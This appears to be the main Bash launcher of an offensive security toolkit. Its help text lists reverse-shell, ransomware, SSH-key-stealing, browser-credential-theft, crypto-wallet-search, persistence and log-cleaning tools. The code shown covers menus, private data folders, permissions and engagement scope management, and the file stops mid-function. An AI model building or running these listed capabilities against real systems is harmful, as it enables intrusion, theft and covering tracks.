#!/bin/bash

#############################
#/    Author: Adam Hamilton
#/    Created Date: Friday-July-10-2026
#/    Time: 5:55-pm
#/    Purpose: Main script in the CyberSecurityToolKit tool set
#/    Url: https://github.com/adamhamilton44/CyberSecurityToolKit
#/    Version: v3.0.5
#############################
#/
#/    NAME:
#/                 cstk - A multi functional tool kit for hackers in multiple phases of an engagement
#/
#/    SYNOPSIS:
#/                 cstk [class option] [tool]
#/
#/    DESCRIPTION:
#/                 class option must be ARG1 and can take long or short form.
#/
#/    OPTIONS:
#/                 -O, --osint
#/                         run a tool from the osint class
#/                 -P, --payload
#/                         run a tool from the payload class
#/                 -X, --postx
#/                         run a tool from the post exploit class
#/                 -E, --etc
#/                         run a tool from the etc class
#/                 -h, -H, --help
#/                         short form help shows a short help menu, long form help shows a full help menu
#/                 -v, -V, --version
#/                         short form shows version number only, long form shows full version number
#/                 -T, --tty
#/                         display the guide for upgrading a basic Linux shell to a full TTY
#/                 -C, --check-updates
#/                         check CSTK-managed packages and repositories for available updates
#/                 -U, --update
#/                         check and interactively update CSTK-managed packages and repositories
#/                 --auto-update on [HH:MM]|off|status
#/                         control automatic daily update checks (installation remains interactive)
#/                 -D, --defense
#/                         open the read-only defensive assessment tools
#/                 --private-data
#/                         manage the current user's private Loot, Malware, Logs, and logging preference
#/                 --doctor
#/                         run read-only CSTK installation and environment diagnostics
#/                 --tour
#/                         display or replay the guided CSTK introduction
#/                 --control engagements
#/                         list local engagement records (compatibility alias; no API service required)
#/                 --refresh-hashes
#/                         interactively authorize and rebuild the local integrity manifest
#/                 --engagement-template
#/                         export a private JSON questionnaire to edit offline
#/                 --engagement-import FILE.json
#/                         import an edited JSON form as a draft (never activates)
#/                 --engagement-resume
#/                         resume an automatically saved questionnaire by number
#/                 --report ENGAGEMENT_ID
#/                         encrypted notes, guarded capture, review and Word/PDF reports
#/                 -G, --engagements
#/                         manage engagements, scope, lifecycle and guarded operations
#/                         choose C for a new draft, or F to finish only missing answers
#/                 --use ID [class tool]
#/                         select an active engagement for this process
#/    EXECUTION MODES:
#/                 Start in local mode. G / --engagements opens optional engagement management.
#/                 Local Lynis and project audits require no engagement or LAB confirmation.
#/                 Main-menu L requires LAB confirmation for unsupported legacy tools.
#/                 Direct legacy routes remain blocked without standalone lab selection.
#/                 Web Check start can request LAB interactively; stop/status need no selection.
#/    TOOLS:
#//D  DEFENSE CLASS:          -D | --defense
#//D  l | --linux-audit         Local Lynis audit (separate legacy executable requires LAB)
#//D  w | --web-tls             Read-only Web/TLS assessment; requires an explicit HTTP/HTTPS URL
#//D  c | --web-check           Local Web Check: start | stop | status (standalone lab)
#//D  p | --project             Trivy project audit; explicit local directory required
#//O
#//O  OSINT CLASS:            -O | --osint
#//O  ------------------------------------------------------------------------------------------
#//O  nmap help                n | --nmap        nmap helper + slower ping sweeper
#//O  ipsweeper                s | --sweep       very fast IP sweeper (last octet 1-255)
#//O  iplookup                 f | --findip      find geolocation, ISP, open ports, and possible vulnerabilities of an IP address
#//O  auto enumerate           e | --enum        automated website enumeration
#//O  email parser             b | --breached    check breached emails/password combos
#//O  dorks helper             g | --google      Google dorks helper (7k+ entries, fzf)
#//O  social email search      m | --email       search 100+ social sites for an email address
#//O  passwd attack tool       p | --pass        offline/online password cracking helper
#//O  auto vuln finder         v | --vuln        automated vulnerability checks
#//O  username generator       u | --username    generate a number of usernames from a source id
#//O  ssh enumeration          h | --ssh         enumeration script of remote host on port 22
#//O  firewall detection       w | --waf         check an online web server for a firewall or IDS
#//O
#//P
#//P  PAYLOAD CLASS:          -P |  --payload
#//P  ------------------------------------------------------------------------------------------
#//P  netcat payloads          n | --netcat     create a netcat binding/reverse shell script
#//P  linux reverse shell      v | --revshell   multiple Linux reverse shells wrapped into a single script and attempts to use them 1 by 1
#//P  ransomware scripts       r | --ransom     encryption/decryption ransomware scripts
#//P  reverse shells (all)     p | --revall     many reverse shells options for multiple os's with encoding and encryption
#//P  no touch payload         t | --notouch    in-memory payloads that avoid touching disk
#//P  DoS bomb attack          b | --bomb       memory-overload helper (DoS)
#//P  SSH stealer              s | --ssh        collect and tamper with SSH keys
#//P  metasploit payloads      m | --msf        msfvenom/metasploit helper
#//P  apk embedding            a | --apk        embed payload into APK
#//P  Command and Control      c | --cnc        command and control server for access to remote targets with payload options
#//P
#//X
#//X  POST EXPLOIT CLASS:     -X | --postx
#//X  ------------------------------------------------------------------------------------------
#//X  on start                 s | --onstart    add a command to run on reboot
#//X  files of interest        i | --foi        search for interesting files on linux systems
#//X  in memory audit          e | --inmemory   best-effort audit for recoverable passwords in supported live processes
#//X  check for VM             v | --vm         did i gain a shell on a virtual machine
#//X  browser thief            b | --browser    extract cookies/passwords/bookmarks/downloads/addons from a webbrowser
#//X  crypto thief             c | --crypto     search for crypto wallet patterns on disk (regex)
#//X  gtfo bugs                g | --gtfo       check permissive file permissions for escalation
#//X  bruteforce               f | --force      brute-force a protected archives (zip,7z,rar)
#//X  linux exploit kit        k | --kernel     check kernel for known exploits and fetch PoCs
#//X
#//E
#//E  ETC CLASS:              -E | --etc
#//E  ------------------------------------------------------------------------------------------
#//E  array encrypt            a | --array      create obfuscated shell scripts using arrays
#//E  extract arch             x | --extract    extract many archive type files (zip,tar,7z,deb,..)
#//E  webserver                w | --webserver  start a simple web server (python/php/apache)
#//E  users and shells         u | --users      list users and their default shells
#//E  openssl helper           o | --openssl    hashing, keys, encrypt/decrypt helpers
#//E  gpg lookalike            l | --lookalike  create a secret message that looks like a gpg key
#//E  create binary            e | --exe        compile a Bash script into an executable wrapper
#//E  log cleaning tool        c | --clean      helper scripts to clean selected logs
#//E  hash identify            h | --hashid     attempts to identify the hash type from user input or a file
#//E  portable assessment kit  z | --zip        export the Zip2Go local assessment archive
#//E  arsenal-ng               g | --ng         use the current systems arsenal of tools to your advantage with syntax and usage help
#//E  AI analyst               i | --ai         defensive model-assisted analysis without autonomous tools or shell access
#//E
#//S
#//S  Examples:
#//S  [ sudo cstk -Dw https://example.com/ ] Web/TLS assessment
#//S  [ sudo cstk --defense --web-tls https://example.com/ ] Web/TLS assessment
#//S  [ sudo cstk -Dc start ] Start/open local Web Check (asks for LAB); stop/status also accepted
#//S  [ sudo cstk -Dp /absolute/project/path ] Trivy dependency, secret, IaC and license audit
#//S  [ sudo cstk -Ei ] Open AI Analyst; type /setup to configure your provider
#//S  [ sudo cstk -Dl ] OR [ sudo cstk --defense --linux-audit ] Local Lynis audit (no LAB)
#//S  [ sudo cstk --engagement-template ] Save an offline JSON form
#//S  [ sudo cstk --engagement-import /path/form.json ] Import as draft only
#//S  [ sudo cstk --engagement-resume ] Resume saved questionnaire answers
#//S  [ sudo cstk --report ID ] Encrypted notes, guarded capture and reviewed reports
#//S  [ sudo cstk --engagements ] Manage engagements; C starts a draft, F finishes missing answers
#//S  [ sudo cstk --use ID ] Select an active engagement for the menu session
#//S  [ sudo cstk -On ] OR  [ sudo cstk --osint --nmap      ]  Run OSINT nmap helper
#//S  [ sudo cstk -Pn ] OR  [ sudo cstk --payload --netcat  ]  Run payload netcat helper
#//S  [ sudo cstk -Xe ] OR  [ sudo cstk --postx --inmemory  ]  Run the best-effort live-memory password audit
#//S  [ sudo cstk -Ea ] OR  [ sudo cstk --etc --array       ]  Run etc array encoder
#//S  [ sudo cstk -T  ] OR  [ sudo cstk --tty               ]  Display the TTY shell upgrade guide
#//S  [ sudo cstk -C  ] OR  [ sudo cstk --check-updates     ]  Check for CSTK-managed updates
#//S  [ sudo cstk -U  ] OR  [ sudo cstk --update             ]  Check and install approved updates
#//S  [ sudo cstk --auto-update on [HH:MM]|off|status         ]  Control scheduled updates
#//S  [ sudo cstk --private-data                            ]  Manage private Loot, Malware, Logs, and backups
#//S  [ sudo cstk --doctor                                  ]  Run read-only installation diagnostics
#//S  [ sudo cstk --tour                                    ]  Replay the guided introduction
#//S  [ sudo cstk --control engagements                       ]  List local engagement records (compatibility alias)
#//S
#//V  v3.0.5
#//W  version: 3.0.5
#/

IFS=$'\n\t'
umask 077
[[ $UID -ne 0 ]] && { echo "Run as root" && exit 2 ; }
if [[ -t 1 ]]; then
    R=$'\e[38;2;255;5;215m' # red
    G=$'\e[38;2;5;255;5m' # green
    Y=$'\e[38;2;245;255;25m' # yellow
    B=$'\e[38;2;0;135;135m' # blue
    P=$'\e[38;2;185;25;185m' # purple
    g=$'\e[38;2;125;125;125m' # gray
    O=$'\e[38;2;255;60;60m' # orange
    D=$'\e[38;2;0;80;60m' # dark
    C=$'\e[38;2;185;60;30m' # cyan
    X=$'\e[0m' # reset
    R="${R:-$'\e[1;31m'}" # default to 16 color red if 255 color unavailable
    G="${G:-$'\e[1;32m'}" # "" green
    Y="${Y:-$'\e[1;33m'}" # "" yellow
    B="${B:-$'\e[1;34m'}" # "" blue
    P="${P:-$'\e[1;35m'}" # "" purple
    C="${C:-$'\e[1;36m'}" # "" cyan
    O="${O:-$'\e[1;37m'}" # "" orange
    D="${D:-$'\e[1;38m'}" # "" dark
    g="${g:-$'\e[1;39m'}" # "" gray
else
    R="" # else NO COLOR
    G=""
    Y=""
    B=""
    P=""
    g=""
    O=""
    D=""
    C=""
    X=""
fi
AA=" ==> " # base folder CyberSecurityToolKit
AO="Osint ==> " # /Osint
AP="Payloads ==> " # /Payload
AX="Post Exploit ==> " # /PostEx
AE="Etc ==> " # /Etc
user=$(echo "${SUDO_USER:-$(whoami)}") # USER NAME
DATE=$(date) # Today's DATE
# Resolve this entrypoint, including symlinks, so a development checkout never
# combines its menu with helpers from a different installed checkout.
home_dir="$(dirname -- "$(realpath -e -- "${BASH_SOURCE[0]}")")" || exit 1
export home_dir  # allow cstk home directory for all scripts

security_checks="$home_dir/Other/SecurityChecks" # directory for security checking user password and sha256sum files of cstk executables
config_file="$security_checks/.auth_config" # config file to store user option login
fonts_config_file="$security_checks/.fonts_config" # config file to store the animated header option
auto_update_unit="cstk-auto-update.timer"
hash_file="$security_checks/.hash_list.txt" # user chosen password hashed
log=""                            # initialized to the invoking user's private Logs directory
bin="$home_dir/scripts/bin"      # where all the exe files are located
lib="$home_dir/scripts/lib"      # where all the library files are located
. "$lib/arguments_frame"         # source the arguments frame shown before each script runs
if [[ -r "$lib/Fonts" ]]; then
    . "$lib/Fonts"               # optional animated startup headers
fi
cstk_wrapper="/usr/local/bin/cstk_wrapper" # wrapper script used for a temporary PATH environment to bin directory
lib_decryption_key="/etc/cstk/lib_decryption.key"
readonly integrity_refresh_key_sha256="085515d0891eb35f61637a371e4d3fafea04e5ae714180a1fb3324ab91f42073"

initialize_user_context() {
    local passwd_record

    passwd_record="$(getent passwd "$user")" || {
        echo -e "${R}[ ERROR ] Unable to find the invoking user's account: $user${X}" >&2
        return 1
    }

    IFS=: read -r _ _ _ _ _ user_home _ <<<"$passwd_record"
    user_home="$(realpath -e "$user_home")" || return 1
    user_group="$(id -gn "$user")" || return 1

    if [[ -z "$user_home" || "$user_home" != /* || ! -d "$user_home" ]]; then
        echo -e "${R}[ ERROR ] The invoking user does not have a usable home directory.${X}" >&2
        return 1
    fi

    CSTK_USER_DATA_DIR="$user_home/.local/share/cstk"
    CSTK_LOOT_DIR="$CSTK_USER_DATA_DIR/Loot"
    CSTK_MALWARE_DIR="$CSTK_USER_DATA_DIR/Malware"
    CSTK_LOG_DIR="$CSTK_USER_DATA_DIR/Logs"
    CSTK_KEYS_DIR="$CSTK_USER_DATA_DIR/Keys"
    CSTK_LOG_CONFIG="$CSTK_USER_DATA_DIR/.logging_enabled"
    cstk_export_dir="$user_home/CSTK-Exports"
    Loot="$CSTK_LOOT_DIR"
    Malware="$CSTK_MALWARE_DIR"
    Keys="$CSTK_KEYS_DIR"
    log="$CSTK_LOG_DIR"

    if [[ -r "$CSTK_LOG_CONFIG" ]]; then
        IFS= read -r CSTK_LOGGING_LEVEL < "$CSTK_LOG_CONFIG"
    else
        CSTK_LOGGING_LEVEL="basic"
    fi
    [[ "$CSTK_LOGGING_LEVEL" == "on" ]] && CSTK_LOGGING_LEVEL="basic"
    if [[ "$CSTK_LOGGING_LEVEL" != "basic" &&
          "$CSTK_LOGGING_LEVEL" != "full" &&
          "$CSTK_LOGGING_LEVEL" != "off" ]]; then
        CSTK_LOGGING_LEVEL="basic"
    fi
    if [[ "$CSTK_LOGGING_LEVEL" == "off" ]]; then
        CSTK_LOGGING_ENABLED="off"
    else
        CSTK_LOGGING_ENABLED="on"
    fi

    export user user_home CSTK_USER_DATA_DIR CSTK_LOOT_DIR CSTK_MALWARE_DIR CSTK_LOG_DIR CSTK_KEYS_DIR
    export CSTK_LOG_CONFIG CSTK_LOGGING_ENABLED CSTK_LOGGING_LEVEL Loot Malware Keys log
}

run_as_cstk_user() {
    if [[ "$user" == "root" ]]; then
        "$@"
    elif command -v runuser >/dev/null 2>&1; then
        runuser -u "$user" -- "$@"
    else
        sudo -u "$user" -- "$@"
    fi
}

secure_user_data_permissions() {
    [[ -n "${CSTK_USER_DATA_DIR:-}" && -d "$CSTK_USER_DATA_DIR" ]] || return 0
    [[ ! -L "$CSTK_USER_DATA_DIR" ]] || return 1

    chown -R -P -- "$user:$user_group" "$CSTK_USER_DATA_DIR" || return 1
    chmod -R go-rwx -- "$CSTK_USER_DATA_DIR" || return 1
    chmod 700 -- "$CSTK_USER_DATA_DIR" "$Loot" "$Malware" "$CSTK_LOG_DIR" "$Keys"
    if [[ -f "$CSTK_LOG_CONFIG" ]]; then
        chmod 600 -- "$CSTK_LOG_CONFIG"
    fi
}

prepare_user_data_dirs() {
    local data_path

    if [[ "$(realpath -m "$CSTK_USER_DATA_DIR")" != "$CSTK_USER_DATA_DIR" ]]; then
        echo -e "${R}[ ERROR ] The private CSTK data path must stay inside the user home directory.${X}" >&2
        return 1
    fi

    for data_path in "$CSTK_USER_DATA_DIR" "$Loot" "$Malware" "$CSTK_LOG_DIR" "$Keys"; do
        if [[ -L "$data_path" ]]; then
            echo -e "${R}[ ERROR ] Refusing a symbolic link in the private CSTK data path: $data_path${X}" >&2
            return 1
        fi
    done

    if ! run_as_cstk_user mkdir -p -- "$Loot" "$Malware" "$CSTK_LOG_DIR" "$Keys"; then
        echo -e "${R}[ ERROR ] Unable to create private CSTK data folders.${X}" >&2
        return 1
    fi

    for data_path in "$CSTK_USER_DATA_DIR" "$Loot" "$Malware" "$CSTK_LOG_DIR" "$Keys"; do
        if [[ ! -d "$data_path" || -L "$data_path" ]]; then
            echo -e "${R}[ ERROR ] Unsafe private CSTK data path: $data_path${X}" >&2
            return 1
        fi
    done

    if [[ ! -f "$CSTK_LOG_CONFIG" ]]; then
        printf 'basic\n' > "$CSTK_LOG_CONFIG" || return 1
    fi

    secure_user_data_permissions || {
        echo -e "${R}[ ERROR ] Unable to secure the private CSTK data folders.${X}" >&2
        return 1
    }
}

set_runtime_logging() {
    local choice
    echo "Choose runtime logging detail:"
    echo "1 - Off"
    echo "2 - Basic metadata (recommended)"
    echo "3 - Full command output and arguments (may contain secrets)"
    read -r -p "Logging level ==> " choice
    case "$choice" in
        1|off) CSTK_LOGGING_LEVEL="off" ;;
        2|basic) CSTK_LOGGING_LEVEL="basic" ;;
        3|full)
            echo -e "${Y}[ WARNING ] Full logs may store credentials, tokens, targets, and tool output.${X}"
            read -r -p "Enable full logging? [y/N]: " choice
            [[ "$choice" =~ ^[Yy]$ ]] || return 0
            CSTK_LOGGING_LEVEL="full"
            ;;
        *) echo -e "${Y}Choose 1, 2, or 3.${X}"; return 2 ;;
    esac

    printf '%s\n' "$CSTK_LOGGING_LEVEL" > "$CSTK_LOG_CONFIG" || {
        echo -e "${R}[ ERROR ] Unable to save the runtime logging preference.${X}" >&2
        return 1
    }
    if [[ "$CSTK_LOGGING_LEVEL" == "off" ]]; then
        CSTK_LOGGING_ENABLED="off"
    else
        CSTK_LOGGING_ENABLED="on"
    fi
    export CSTK_LOGGING_ENABLED CSTK_LOGGING_LEVEL
    secure_user_data_permissions || return 1
    echo -e "${G}[ OK ] Runtime tool logging level is now $CSTK_LOGGING_LEVEL.${X}"
}

runtime_logging_enabled() {
    [[ "$CSTK_LOGGING_LEVEL" != "off" ]]
}

prepare_export_dir() {
    if [[ "$(realpath -m "$cstk_export_dir")" != "$cstk_export_dir" ]]; then
        echo -e "${R}[ ERROR ] The CSTK export path must stay inside the user home directory.${X}" >&2
        return 1
    fi
    if [[ -L "$cstk_export_dir" ]]; then
        echo -e "${R}[ ERROR ] Refusing symbolic-link export folder: $cstk_export_dir${X}" >&2
        return 1
    fi

    run_as_cstk_user mkdir -p -- "$cstk_export_dir" || return 1
    [[ -d "$cstk_export_dir" && ! -L "$cstk_export_dir" ]] || return 1
    run_as_cstk_user chmod 700 -- "$cstk_export_dir"
}

copy_legacy_bank_data() {
    local answer copied source destination
    local legacy_loot="$home_dir/Bank/Loot"
    local legacy_malware="$home_dir/Bank/Malware"

    if [[ ! -d "$legacy_loot" && ! -d "$legacy_malware" ]]; then
        echo -e "${Y}[ INFO ] No legacy Bank/Loot or Bank/Malware folders were found.${X}"
        return 0
    fi

    echo -e "${Y}This copies legacy shared files into $CSTK_USER_DATA_DIR.${X}"
    echo "Existing private files will not be overwritten, and the originals will remain untouched."
    read -r -p "Continue? [y/N]: " answer
    [[ "$answer" =~ ^[Yy]$ ]] || return 0

    copied="no"
    for source in "$legacy_loot" "$legacy_malware"; do
        [[ -d "$source" ]] || continue
        if [[ "$source" == "$legacy_loot" ]]; then
            destination="$Loot"
        else
            destination="$Malware"
        fi
        cp -a --no-clobber -- "$source/." "$destination/" || return 1
        copied="yes"
    done

    secure_user_data_permissions || return 1
    if [[ "$copied" == "yes" ]]; then
        echo -e "${G}[ OK ] Legacy files copied without overwriting private files.${X}"
    fi
}

create_private_data_archive() {
    local format archive stamp archiver
    local -a folders=(Loot Malware Logs Keys)
    format="$1"
    stamp="$(date +%Y%m%d-%H%M%S-%N)"

    secure_user_data_permissions || return 1
    if [[ -e "$CSTK_ENGAGEMENTS_DIR" || -L "$CSTK_ENGAGEMENTS_DIR" ]]; then
        [[ -d "$CSTK_ENGAGEMENTS_DIR" && ! -L "$CSTK_ENGAGEMENTS_DIR" ]] || {
            echo 'Cannot safely back up the Engagements directory.' >&2
            return 1
        }
        folders+=(Engagements)
    fi
    prepare_export_dir || {
        echo -e "${R}[ ERROR ] Unable to prepare $cstk_export_dir.${X}" >&2
        return 1
    }

    case "$format" in
        plain)
            archive="$cstk_export_dir/cstk-private-data-$stamp.tar.gz"
            if ! run_as_cstk_user tar --create --gzip --file "$archive" \
                --directory "$CSTK_USER_DATA_DIR" "${folders[@]}"; then
                rm -f -- "$archive"
                return 1
            fi
            ;;
        encrypted)
            archiver="$(command -v 7z || command -v 7zz || true)"
            if [[ -z "$archiver" ]]; then
                echo -e "${R}[ ERROR ] 7-Zip is not installed. Run the CSTK installer, then try again.${X}" >&2
                return 1
            fi
            archive="$cstk_export_dir/cstk-private-data-$stamp.7z"
            echo -e "${Y}7-Zip will ask twice for a password. The password is not stored by CSTK.${X}"
            if ! (
                cd -- "$CSTK_USER_DATA_DIR" &&
                run_as_cstk_user "$archiver" a -t7z -mhe=on -p "$archive" "${folders[@]}"
            ); then
                rm -f -- "$archive"
                return 1
            fi
            ;;
        *)
            return 2
            ;;
    esac

    if [[ ! -f "$archive" || -L "$archive" ]]; then
        echo -e "${R}[ ERROR ] The backup was not created as a safe regular file.${X}" >&2
        return 1
    fi
    run_as_cstk_user chmod 600 -- "$archive" || return 1
    echo -e "${G}[ OK ] Private backup created: $archive${X}"
}

private_data_menu() {
    local choice

    if [[ ! -t 0 || ! -t 1 ]]; then
        echo -e "${R}[ ERROR ] The private-data manager requires an interactive terminal.${X}" >&2
        return 2
    fi

    while true; do
        clear
        echo -e "${O}CSTK Private User Data${X}"
        echo
        echo "User:       $user"
        echo "Loot:       $Loot"
        echo "Malware:    $Malware"
        echo "Keys:       $Keys"
        echo "Logs:       $CSTK_LOG_DIR"
        echo "Logging:    $CSTK_LOGGING_LEVEL"
        echo "Backups:    $cstk_export_dir"
        echo
        echo "Other ordinary users cannot access these mode-700 folders."
        echo "Root and accounts with sudo privileges can still access system data."
        echo
        echo "1 - Reapply private ownership and permissions"
        echo "2 - Copy legacy shared Bank files here (no overwrite)"
        echo "3 - Create a private .tar.gz backup"
        echo "4 - Create a password-protected .7z backup (recommended)"
        echo "5 - Set runtime logging detail (off/basic/full)"
        echo "X - Return"
        echo
        read -r -p "Private Data ==> " choice

        case "$choice" in
            1) secure_user_data_permissions &&
               echo -e "${G}[ OK ] Private permissions reapplied.${X}" ;;
            2) copy_legacy_bank_data ;;
            3) create_private_data_archive plain ;;
            4) create_private_data_archive encrypted ;;
            5) set_runtime_logging ;;
            [Xx]) return 0 ;;
            *) echo -e "${Y}Choose 1, 2, 3, 4, 5, or X.${X}" ;;
        esac

        echo
        read -r -p "Press Enter to continue..."
    done
}

finish_cstk_session() {
    local rc=$?
    stop_engagement_hud
    tput csr 0 "$(( $(tput lines 2>/dev/null || echo 24) - 1 ))" 2>/dev/null || true
    trap - EXIT
    secure_user_data_permissions >/dev/null 2>&1 || true
    exit "$rc"
}

initialize_user_context || exit 1
CSTK_ENGAGEMENTS_DIR="$CSTK_USER_DATA_DIR/Engagements"
engagement_helper="$bin/Etc_engagement"
# Caller-provided selection variables cannot establish an engagement session.
unset CSTK_ENGAGEMENT_ID CSTK_ENGAGEMENT_SLUG CSTK_ENGAGEMENT_DIR CSTK_ENGAGEMENT_STATE
unset CSTK_SCOPE_REVISION CSTK_SCOPE_SHA256 CSTK_SESSION_ID CSTK_STANDALONE_LAB
export CSTK_ENGAGEMENTS_DIR
run_engagement_helper() {
    if [[ ! -x "$engagement_helper" || -L "$engagement_helper" ]]; then
        echo -e "${R}[ ERROR ] CSTK engagement manager not found: $engagement_helper${X}" >&2
        return 1
    fi
    if [[ ! -d "$CSTK_ENGAGEMENTS_DIR" ]]; then
        run_as_cstk_user mkdir -p -m 700 -- "$CSTK_ENGAGEMENTS_DIR" || return 1
    fi
    [[ ! -L "$CSTK_ENGAGEMENTS_DIR" ]] || { echo 'Unsafe Engagements directory.' >&2; return 1; }
    run_as_cstk_user env HOME="$user_home" USER="$user" LOGNAME="$user" \
        "$engagement_helper" --root "$CSTK_ENGAGEMENTS_DIR" "$@"
}

apply_engagement_selection() {
    local identifier selection_output key value

    identifier="$1"
    selection_output="$(run_engagement_helper select "$identifier" --format tsv)" || return 1

    while IFS=$'\t' read -r key value; do
        case "$key" in
            CSTK_ENGAGEMENT_ID) CSTK_ENGAGEMENT_ID="$value" ;;
            CSTK_ENGAGEMENT_SLUG) CSTK_ENGAGEMENT_SLUG="$value" ;;
            CSTK_ENGAGEMENT_DIR) CSTK_ENGAGEMENT_DIR="$value" ;;
            CSTK_ENGAGEMENT_STATE) CSTK_ENGAGEMENT_STATE="$value" ;;
            CSTK_SCOPE_REVISION) CSTK_SCOPE_REVISION="$value" ;;
            CSTK_SCOPE_SHA256) CSTK_SCOPE_SHA256="$value" ;;
            CSTK_SESSION_ID) CSTK_SESSION_ID="$value" ;;
            CSTK_LOOT_DIR) CSTK_LOOT_DIR="$value" ;;
            CSTK_MALWARE_DIR) CSTK_MALWARE_DIR="$value" ;;
            CSTK_LOG_DIR) CSTK_LOG_DIR="$value" ;;
            CSTK_EVIDENCE_DIR) CSTK_EVIDENCE_DIR="$value" ;;
            CSTK_REPORT_DIR) CSTK_REPORT_DIR="$value" ;;
            CSTK_AUDIT_DIR) CSTK_AUDIT_DIR="$value" ;;
            CSTK_RUNS_DIR) CSTK_RUNS_DIR="$value" ;;
            CSTK_TEMP_DIR) CSTK_TEMP_DIR="$value" ;;
            *)
                echo -e "${R}[ ERROR ] Unexpected engagement selection field: $key${X}" >&2
                return 1
                ;;
        esac
    done <<< "$selection_output"

    if [[ -z "$CSTK_ENGAGEMENT_ID" || -z "$CSTK_ENGAGEMENT_DIR" ||
          -z "$CSTK_SCOPE_REVISION" || -z "$CSTK_SCOPE_SHA256" ||
          "$CSTK_ENGAGEMENT_STATE" != "active" ]]; then
        echo -e "${R}[ ERROR ] The engagement selection was incomplete or inactive.${X}" >&2
        return 1
    fi

    CSTK_KEYS_DIR="$CSTK_ENGAGEMENT_DIR/Keys"
    [[ ! -L "$CSTK_KEYS_DIR" ]] || { echo "Unsafe engagement Keys directory" >&2; return 1; }
    run_as_cstk_user mkdir -p -- "$CSTK_KEYS_DIR" || return 1
    Keys="$CSTK_KEYS_DIR"
    export CSTK_KEYS_DIR Keys
    Loot="$CSTK_LOOT_DIR"
    Malware="$CSTK_MALWARE_DIR"
    log="$CSTK_LOG_DIR"
    unset CSTK_STANDALONE_LAB
    export CSTK_ENGAGEMENT_ID CSTK_ENGAGEMENT_SLUG CSTK_ENGAGEMENT_DIR
    export CSTK_ENGAGEMENT_STATE CSTK_SCOPE_REVISION CSTK_SCOPE_SHA256 CSTK_SESSION_ID
    export CSTK_LOOT_DIR CSTK_MALWARE_DIR CSTK_LOG_DIR CSTK_EVIDENCE_DIR CSTK_REPORT_DIR
    export CSTK_AUDIT_DIR CSTK_RUNS_DIR CSTK_TEMP_DIR Loot Malware log

    secure_user_data_permissions || {
        echo -e "${R}[ ERROR ] Unable to secure the selected engagement workspace.${X}" >&2
        return 1
    }
    start_engagement_hud
    echo -e "${G}[ OK ] Engagement selected for this CSTK session: $CSTK_ENGAGEMENT_SLUG"
    echo -e "${g}Revision $CSTK_SCOPE_REVISION (${CSTK_SCOPE_SHA256:0:12})${X}"
}

choose_engagement_for_session() {
    local identifier
    [[ -t 0 && -t 1 ]] || { echo 'Use --use ENGAGEMENT_ID for non-interactive selection.' >&2; return 2; }
    identifier="$(run_engagement_helper pick --active-only)" || return 2
    apply_engagement_selection "$identifier"
}

engagement_manager_menu() {
    local choice identifier state config_path
    [[ -t 0 && -t 1 ]] || { echo 'Engagement management needs an interactive terminal.' >&2; return 2; }
    while true; do
        clear
        printf '%b\n' "${C}CSTK ENGAGEMENT - set up once, select by number${X}" \
            "${g}A draft stores your answers. Review and activation are separate steps.${X}"
        printf '%b\n' "${C}SETUP AND REPORTING${X}" \
            '1 - Create / resume questionnaire (answers save automatically)' \
            '2 - Select an active engagement (choose from a list)' \
            '3 - Review saved scope and activate with written permission' \
            '4 - Encrypted notes, findings and final reports' \
            '5 - Offline JSON form: export, edit later, import' \
            "${C}ASSESSMENT TOOLS - same order as the main menu${X}" \
            '6 - OSINT: guarded TCP connectivity check' \
            '7 - PAYLOADS: unavailable in scoped engagement mode' \
            '8 - POST EXPLOIT: unavailable in scoped engagement mode' \
            '9 - ETC: AI Analyst (optional, operator-controlled)' \
            '10 - DEFENSE: guarded HTTP(S) request' \
            "${C}MANAGEMENT${X}" \
            'P - Pause selected engagement' \
            'F - Finish missing answers in a saved engagement' \
            'I - Inspect a saved engagement' \
            'V - Check what is missing before activation' \
            'R - Revise scope from an edited JSON file' \
            'S - Advanced lifecycle state changes' \
            'X - Return'
        read -r -p 'Engagement ==> ' choice || return 0
        case "$choice" in
            1|[Cc])
                if ! run_engagement_helper create-menu; then
                    printf '%b\n' "${Y}Setup did not create an engagement. Read the message above; saved answers/forms are retained.${X}"
                fi
                ;;
            2|[Uu])
                identifier="$(run_engagement_helper pick --active-only)" && apply_engagement_selection "$identifier"
                ;;
            3)
                identifier="$(run_engagement_helper pick)" && run_engagement_helper prepare "$identifier"
                ;;
            4|[Bb])
                identifier="$(run_engagement_helper pick)" && open_engagement_reporting "$identifier"
                ;;
            5) run_engagement_helper offline ;;
            6|[Nn]) run_guarded_operation tcp ;;
            7|8)
                printf '%b\n' "${Y}These tools do not yet have scope-enforcing adapters. No tool was started.${X}" \
                    'Use the supported guarded checks or record a separately performed assessment in the notebook.'
                ;;
            9) cstk_ai_analyst ;;
            10|[Ww]) run_guarded_operation web ;;
            [Pp])
                if [[ -n "${CSTK_ENGAGEMENT_SLUG:-}" ]]; then
                    run_engagement_helper transition "$CSTK_ENGAGEMENT_SLUG" paused
                else
                    echo 'No selected engagement. Choose 2 first.'
                fi
                ;;
            [Ff])
                identifier="$(run_engagement_helper pick)" || continue
                run_engagement_helper finish "$identifier"
                ;;
            [Ii]|[Vv]|[Rr]|[Ss])
                identifier="$(run_engagement_helper pick)" || continue
                case "$choice" in
                    [Ii]) run_engagement_helper show "$identifier" ;;
                    [Vv]) run_engagement_helper validate "$identifier" ;;
                    [Rr])
                        echo 'Keep the original immutable scope intact. Edit a separate JSON copy and import a new revision.'
                        read -r -p 'Reviewed JSON file path: ' config_path
                        run_engagement_helper revise "$identifier" --config "$config_path"
                        ;;
                    [Ss])
                        printf '%s\n' '1 - ready' '2 - active' '3 - paused' '4 - closed' '5 - archived' '0 - Cancel'
                        read -r -p 'New state number: ' state
                        case "$state" in
                            1) state=ready ;; 2) state=active ;; 3) state=paused ;;
                            4) state=closed ;; 5) state=archived ;; *) continue ;;
                        esac
                        run_engagement_helper transition "$identifier" "$state"
                        ;;
                esac
                ;;
            [Xx]) return 0 ;;
            *) printf '%b\n' "${Y}Choose a displayed number or letter.${X}" ;;
        esac
        read -r -p 'Press Enter to continue...' || return 0
    done
}

open_engagement_reporting() {
    local identifier="$1" rc
    [[ -n "$identifier" ]] || { echo 'An engagement ID is required.' >&2; return 2; }
    stop_engagement_hud
    tput csr 0 "$(( $(tput lines 2>/dev/null || echo 24) - 1 ))" 2>/dev/null || true
    clear
    run_engagement_helper report "$identifier"
    rc=$?
    start_engagement_hud
    return "$rc"
}

stop_engagement_hud() {
    if [[ -n "${CSTK_HUD_PID:-}" ]]; then
        kill "$CSTK_HUD_PID" 2>/dev/null || true
        wait "$CSTK_HUD_PID" 2>/dev/null || true
        unset CSTK_HUD_PID
    fi
}

start_engagement_hud() {
